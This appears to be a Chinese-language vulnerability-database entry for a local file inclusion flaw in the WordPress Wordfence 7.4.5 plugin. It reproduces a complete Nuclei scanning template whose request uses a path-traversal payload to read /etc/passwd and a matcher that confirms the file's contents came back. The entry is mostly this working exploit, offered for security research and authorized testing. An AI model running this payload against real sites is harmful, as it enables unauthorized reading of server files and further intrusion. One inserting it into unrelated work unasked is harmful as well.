---
title: 'wordpress-wordfence-lfi: WordPress Wordfence 7.4.5 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Wordfence
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_H6FTdCy-i4FzqMq29xKNGbjoR2aGZqRkGp3mJrixgA8TNWTdlbcjbBROkWpgykEF9h0F60vnQ2JSXrj3hWCWe2zpyLOJYnYwCCaU70bPuuUxG6NbmM
references:
- https://www.exploit-db.com/exploits/48061
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/wordpress-wordfence-lfi.yaml
- https://s4e.io/tools/wordpress-wordfence-local-file-inclusion
- https://www.nmmapper.com/st/exploitdetails/48061/42367/wordpress-plugin-wordfence745-local-file-disclosure/
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
---

# wordpress-wordfence-lfi: WordPress Wordfence 7.4.5 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_H6FTdCy-i4FzqMq29xKNGbjoR2aGZqRkGp3mJrixgA8TNWTdlbcjbBROkWpgykEF9h0F60vnQ2JSXrj3hWCWe2zpyLOJYnYwCCaU70bPuuUxG6NbmM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Wordfence
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Wordfence 7.4.5 is vulnerable to local file inclusion.

## PoC

```yaml
id: wordpress-wordfence-lfi

info:
  name: WordPress Wordfence 7.4.5 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Wordfence 7.4.5 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/48061
    - https://www.nmmapper.com/st/exploitdetails/48061/42367/wordpress-plugin-wordfence745-local-file-disclosure/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wordfence,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wordfence/lib/wordfenceClass.php?file=/../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008891abdb3fd3329df4d393c725193ce6ee119fb3342d34fa53b565a33c921e53022100cc103088d64dbcf9f8b2228ca79e56c48dea4e62bc3c9bdc3cf80cba943db02b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-wordfence-lfi-wordpress-wordfence-7-4-5-local-file-inclusion.yaml`](../../pocs/2025/2025_wordpress-wordfence-lfi-wordpress-wordfence-7-4-5-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-lfi.yaml
- https://www.exploit-db.com/exploits/48061
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/wordpress-wordfence-lfi.yaml
- https://s4e.io/tools/wordpress-wordfence-local-file-inclusion
- https://www.nmmapper.com/st/exploitdetails/48061/42367/wordpress-plugin-wordfence745-local-file-disclosure/
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
